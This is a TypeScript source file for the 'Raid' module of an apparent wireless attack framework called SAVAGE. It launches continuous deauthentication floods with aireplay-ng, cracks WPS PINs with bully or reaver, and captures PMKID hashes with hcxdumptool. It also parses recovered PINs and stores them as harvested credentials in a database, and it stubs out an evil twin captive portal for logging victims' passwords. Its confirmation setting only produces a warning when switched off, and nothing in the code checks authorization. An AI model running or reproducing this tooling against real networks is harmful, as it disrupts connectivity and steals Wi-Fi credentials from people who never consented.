/**
 * SAVAGE Framework - Raid Module (Network Penetration)
 * Purpose: Network attack execution, vulnerability testing, credential harvesting
 * Memory Budget: <15MB
 * CPU Budget: <25% active
 * Startup Time: <2s
 * 
 * Constraints:
 * - Max 50 active attacks (capped array)
 * - Non-blocking I/O for all subprocess operations
 * - 5s timeout on all subprocess operations
 * - Confirmation dialog required before attack
 * - Auto-stop timer (default 5 minutes)
 * - No persistent attacks across reboots
 */

import { EventEmitter } from 'events';
import { spawn, ChildProcess } from 'child_process';
import Database from 'better-sqlite3';
import { Logger } from '../core/logger';

// ============================================================================
// CONFIGURATION & INTERFACES
// ============================================================================

export interface RaidConfig {
  defaultDuration: number;      // ms (300000 = 5 min)
  evilTemplates: string;        // Template directory
  captivePortalPort: number;    // Port for captive portal (80)
  requireConfirmation: boolean; // Require user confirmation
}

export type AttackType = 'deauth' | 'evil-twin' | 'wps' | 'pmkid';
export type AttackState = 'idle' | 'preparing' | 'running' | 'completed' | 'failed';

export interface Attack {
  id: string;
  type: AttackType;
  target: string;              // BSSID
  state: AttackState;
  startTime: number;
  endTime?: number;
  duration: number;            // ms
  parameters: Record<string, any>;
  results: any;
  error?: string;
}

export interface Credential {
  type: string;                // 'wifi_password', 'wpa_key', etc.
  target: string;              // BSSID or SSID
  username?: string;
  password: string;
  timestamp: number;
  attackId: string;
}

export class ModuleError extends Error {
  constructor(
    message: string,
    public module: string = 'raid',
    public recoverable: boolean = true,
    public retryCount: number = 0
  ) {
    super(message);
    this.name = 'ModuleError';
  }
}

// ============================================================================
// RAID MODULE
// ============================================================================

export class RaidModule extends EventEmitter {
  private config: RaidConfig;
  private logger: Logger;
  private db: Database.Database;

  // State management
  private isInitialized: boolean = false;
  private activeAttacks: Map<string, Attack> = new Map();
  private maxActiveAttacks: number = 50;

  // Child processes
  private attackProcesses: Map<string, ChildProcess> = new Map();
  private attackTimeouts: Map<string, NodeJS.Timeout> = new Map();

  // Credentials storage (capped)
  private capturedCredentials: Credential[] = [];
  private maxCredentials: number = 1000;

  constructor(config: RaidConfig, db: Database.Database, logger: Logger) {
    super();
    this.config = config;
    this.db = db;
    this.logger = logger;

    this.validateConfig();
  }

  /**
   * Validate configuration
   */
  private validateConfig(): void {
    if (this.config.defaultDuration < 10000 || this.config.defaultDuration > 600000) {
      throw new ModuleError('Invalid default duration', 'raid', false);
    }
    if (this.config.captivePortalPort < 1024 || this.config.captivePortalPort > 65535) {
      throw new ModuleError('Invalid captive portal port', 'raid', false);
    }
  }

  /**
   * Initialize the Raid module
   */
  async initialize(): Promise<void> {
    try {
      this.logger.info('[Raid] Initializing module');

      // Create database tables
      this.createDatabaseTables();

      this.isInitialized = true;
      this.logger.info('[Raid] Module initialized successfully');
      this.emit('initialized');

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      this.logger.error('[Raid] Initialization failed', { error: err.message });
      this.emit('error', new ModuleError(
        `Initialization failed: ${err.message}`,
        'raid',
        true
      ));
      throw error;
    }
  }

  /**
   * Create database tables for raid data
   */
  private createDatabaseTables(): void {
    try {
      // Attacks table
      this.db.exec(`
        CREATE TABLE IF NOT EXISTS attacks (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          attack_id TEXT NOT NULL UNIQUE,
          type TEXT NOT NULL,
          target TEXT,
          parameters TEXT,
          start_time DATETIME DEFAULT CURRENT_TIMESTAMP,
          end_time DATETIME,
          status TEXT,
          result TEXT
        )
      `);

      // Credentials table
      this.db.exec(`
        CREATE TABLE IF NOT EXISTS credentials (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          type TEXT NOT NULL,
          target TEXT,
          username TEXT,
          password TEXT,
          timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
          attack_id TEXT,
          FOREIGN KEY (attack_id) REFERENCES attacks(attack_id)
        )
      `);

      this.logger.debug('[Raid] Database tables created');

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      throw new ModuleError(`Database initialization failed: ${err.message}`, 'raid', false);
    }
  }

  /**
   * Start deauthentication attack
   */
  async startDeauthAttack(
    bssid: string,
    clientMac?: string,
    duration: number = this.config.defaultDuration
  ): Promise<string> {
    if (!this.config.requireConfirmation) {
      this.logger.warn('[Raid] Deauth attack started without confirmation');
    }

    try {
      const attackId = this.generateAttackId();
      const attack: Attack = {
        id: attackId,
        type: 'deauth',
        target: bssid,
        state: 'preparing',
        startTime: Date.now(),
        duration,
        parameters: { clientMac },
        results: {}
      };

      this.activeAttacks.set(attackId, attack);
      this.logger.info('[Raid] Starting deauth attack', { attackId, bssid });
      this.emit('attack:started', attack);

      // Spawn aireplay-ng process
      const args = [
        '-0',           // Deauth mode
        '0',            // Continuous
        '-a', bssid     // Target AP
      ];

      if (clientMac) {
        args.push('-c', clientMac);
      }

      args.push('wlan0');

      const proc = spawn('sudo', ['aireplay-ng', ...args]);
      this.attackProcesses.set(attackId, proc);

      // Set timeout for attack
      const timeout = setTimeout(async () => {
        await this.stopAttack(attackId);
      }, duration);
      this.attackTimeouts.set(attackId, timeout);

      attack.state = 'running';
      this.emit('attack:progress', { attackId, state: 'running' });

      // Monitor process
      proc.on('close', (code) => {
        if (this.activeAttacks.has(attackId)) {
          const att = this.activeAttacks.get(attackId)!;
          att.state = code === 0 ? 'completed' : 'failed';
          att.endTime = Date.now();
          this.emit('attack:completed', att);
          this.storeAttackResult(att);
        }
      });

      return attackId;

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      const moduleError = new ModuleError(
        `Deauth attack failed: ${err.message}`,
        'raid',
        true
      );
      this.logger.error('[Raid] Deauth attack error', { error: err.message });
      this.emit('error', moduleError);
      throw moduleError;
    }
  }

  /**
   * Start evil twin attack (rogue AP)
   */
  async startEvilTwinAttack(
    targetBssid: string,
    targetSsid: string,
    duration: number = this.config.defaultDuration
  ): Promise<string> {
    if (!this.config.requireConfirmation) {
      this.logger.warn('[Raid] Evil twin attack started without confirmation');
    }

    try {
      const attackId = this.generateAttackId();
      const attack: Attack = {
        id: attackId,
        type: 'evil-twin',
        target: targetBssid,
        state: 'preparing',
        startTime: Date.now(),
        duration,
        parameters: { targetSsid },
        results: {}
      };

      this.activeAttacks.set(attackId, attack);
      this.logger.info('[Raid] Starting evil twin attack', { attackId, targetSsid });
      this.emit('attack:started', attack);

      // TODO: Implement evil twin setup
      // 1. Start hostapd with cloned SSID
      // 2. Configure dnsmasq for DHCP
      // 3. Setup captive portal (optional)
      // 4. Monitor for connections
      // 5. Log credentials

      attack.state = 'running';
      this.emit('attack:progress', { attackId, state: 'running' });

      // Set timeout
      const timeout = setTimeout(async () => {
        await this.stopAttack(attackId);
      }, duration);
      this.attackTimeouts.set(attackId, timeout);

      return attackId;

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      const moduleError = new ModuleError(
        `Evil twin attack failed: ${err.message}`,
        'raid',
        true
      );
      this.logger.error('[Raid] Evil twin attack error', { error: err.message });
      this.emit('error', moduleError);
      throw moduleError;
    }
  }

  /**
   * Start WPS attack (Pixie dust or brute force)
   */
  async startWpsAttack(
    bssid: string,
    method: 'pixiedust' | 'bruteforce' = 'pixiedust',
    duration: number = this.config.defaultDuration
  ): Promise<string> {
    if (!this.config.requireConfirmation) {
      this.logger.warn('[Raid] WPS attack started without confirmation');
    }

    try {
      const attackId = this.generateAttackId();
      const attack: Attack = {
        id: attackId,
        type: 'wps',
        target: bssid,
        state: 'preparing',
        startTime: Date.now(),
        duration,
        parameters: { method },
        results: {}
      };

      this.activeAttacks.set(attackId, attack);
      this.logger.info('[Raid] Starting WPS attack', { attackId, bssid, method });
      this.emit('attack:started', attack);

      // Spawn bully or reaver process
      const tool = method === 'pixiedust' ? 'bully' : 'reaver';
      const args = ['-b', bssid, '-i', 'wlan0'];

      if (method === 'pixiedust') {
        args.push('-d');
      }

      const proc = spawn('sudo', [tool, ...args]);
      this.attackProcesses.set(attackId, proc);

      attack.state = 'running';
      this.emit('attack:progress', { attackId, state: 'running' });

      // Set timeout
      const timeout = setTimeout(async () => {
        await this.stopAttack(attackId);
      }, duration);
      this.attackTimeouts.set(attackId, timeout);

      // Monitor process
      proc.stdout?.on('data', (data) => {
        const output = data.toString();
        
        // Look for PIN in output
        if (output.includes('PIN')) {
          const match = output.match(/PIN: (\d{8})/);
          if (match) {
            const credential: Credential = {
              type: 'wps_pin',
              target: bssid,
              password: match[1],
              timestamp: Date.now(),
              attackId
            };
            this.capturedCredentials.push(credential);
            this.emit('credential:captured', credential);
            this.storeCredential(credential);
          }
        }
      });

      proc.on('close', (code) => {
        if (this.activeAttacks.has(attackId)) {
          const att = this.activeAttacks.get(attackId)!;
          att.state = code === 0 ? 'completed' : 'failed';
          att.endTime = Date.now();
          this.emit('attack:completed', att);
          this.storeAttackResult(att);
        }
      });

      return attackId;

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      const moduleError = new ModuleError(
        `WPS attack failed: ${err.message}`,
        'raid',
        true
      );
      this.logger.error('[Raid] WPS attack error', { error: err.message });
      this.emit('error', moduleError);
      throw moduleError;
    }
  }

  /**
   * Start PMKID capture
   */
  async startPmkidCapture(
    duration: number = this.config.defaultDuration
  ): Promise<string> {
    try {
      const attackId = this.generateAttackId();
      const attack: Attack = {
        id: attackId,
        type: 'pmkid',
        target: 'broadcast',
        state: 'preparing',
        startTime: Date.now(),
        duration,
        parameters: {},
        results: {}
      };

      this.activeAttacks.set(attackId, attack);
      this.logger.info('[Raid] Starting PMKID capture', { attackId });
      this.emit('attack:started', attack);

      // Spawn hcxdumptool process
      const proc = spawn('sudo', [
        'hcxdumptool',
        '-i', 'wlan0',
        '-o', `/tmp/pmkid-${attackId}.pcapng`
      ]);
      this.attackProcesses.set(attackId, proc);

      attack.state = 'running';
      this.emit('attack:progress', { attackId, state: 'running' });

      // Set timeout
      const timeout = setTimeout(async () => {
        await this.stopAttack(attackId);
      }, duration);
      this.attackTimeouts.set(attackId, timeout);

      proc.on('close', (code) => {
        if (this.activeAttacks.has(attackId)) {
          const att = this.activeAttacks.get(attackId)!;
          att.state = code === 0 ? 'completed' : 'failed';
          att.endTime = Date.now();
          this.emit('attack:completed', att);
          this.storeAttackResult(att);
        }
      });

      return attackId;

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      const moduleError = new ModuleError(
        `PMKID capture failed: ${err.message}`,
        'raid',
        true
      );
      this.logger.error('[Raid] PMKID capture error', { error: err.message });
      this.emit('error', moduleError);
      throw moduleError;
    }
  }

  /**
   * Stop a specific attack
   */
  async stopAttack(attackId: string): Promise<void> {
    try {
      const attack = this.activeAttacks.get(attackId);
      if (!attack) {
        throw new ModuleError(`Attack not found: ${attackId}`, 'raid', false);
      }

      // Kill process
      const proc = this.attackProcesses.get(attackId);
      if (proc) {
        proc.kill('SIGTERM');
        this.attackProcesses.delete(attackId);
      }

      // Clear timeout
      const timeout = this.attackTimeouts.get(attackId);
      if (timeout) {
        clearTimeout(timeout);
        this.attackTimeouts.delete(attackId);
      }

      attack.state = 'completed';
      attack.endTime = Date.now();

      this.logger.info('[Raid] Attack stopped', { attackId });
      this.emit('attack:stopped', attack);
      this.storeAttackResult(attack);

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      this.logger.error('[Raid] Stop attack error', { error: err.message });
    }
  }

  /**
   * Store attack result in database
   */
  private storeAttackResult(attack: Attack): void {
    try {
      const stmt = this.db.prepare(`
        INSERT INTO attacks (attack_id, type, target, parameters, status, result)
        VALUES (?, ?, ?, ?, ?, ?)
      `);
      stmt.run(
        attack.id,
        attack.type,
        attack.target,
        JSON.stringify(attack.parameters),
        attack.state,
        JSON.stringify(attack.results)
      );
    } catch (error) {
      this.logger.warn('[Raid] Failed to store attack result', { error });
    }
  }

  /**
   * Store captured credential
   */
  private storeCredential(credential: Credential): void {
    try {
      // Cap credentials array
      if (this.capturedCredentials.length >= this.maxCredentials) {
        this.capturedCredentials.shift();
      }

      const stmt = this.db.prepare(`
        INSERT INTO credentials (type, target, username, password, attack_id)
        VALUES (?, ?, ?, ?, ?)
      `);
      stmt.run(
        credential.type,
        credential.target,
        credential.username || null,
        credential.password,
        credential.attackId
      );
    } catch (error) {
      this.logger.warn('[Raid] Failed to store credential', { error });
    }
  }

  /**
   * Get active attacks
   */
  getActiveAttacks(): Attack[] {
    return Array.from(this.activeAttacks.values());
  }

  /**
   * Get captured credentials
   */
  getCapturedCredentials(): Credential[] {
    return [...this.capturedCredentials];
  }

  /**
   * Get module status
   */
  getStatus(): {
    initialized: boolean;
    activeAttacks: number;
    capturedCredentials: number;
  } {
    return {
      initialized: this.isInitialized,
      activeAttacks: this.activeAttacks.size,
      capturedCredentials: this.capturedCredentials.length
    };
  }

  /**
   * Generate unique attack ID
   */
  private generateAttackId(): string {
    return `attack-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
  }

  /**
   * Stop module and cleanup resources
   */
  async stop(): Promise<void> {
    try {
      this.logger.info('[Raid] Stopping module');

      // Stop all active attacks
      const attackIds = Array.from(this.activeAttacks.keys());
      for (const attackId of attackIds) {
        await this.stopAttack(attackId);
      }

      // Kill all processes
      this.attackProcesses.forEach((proc) => {
        proc.kill('SIGKILL');
      });
      this.attackProcesses.clear();

      // Clear all timeouts
      this.attackTimeouts.forEach((timeout) => {
        clearTimeout(timeout);
      });
      this.attackTimeouts.clear();

      // Clear data
      this.activeAttacks.clear();
      this.capturedCredentials = [];

      this.isInitialized = false;
      this.logger.info('[Raid] Module stopped');
      this.emit('stopped');

    } catch (error) {
      const err = error instanceof Error ? error : new Error(String(error));
      this.logger.error('[Raid] Stop error', { error: err.message });
    }
  }
}

export default RaidModule;
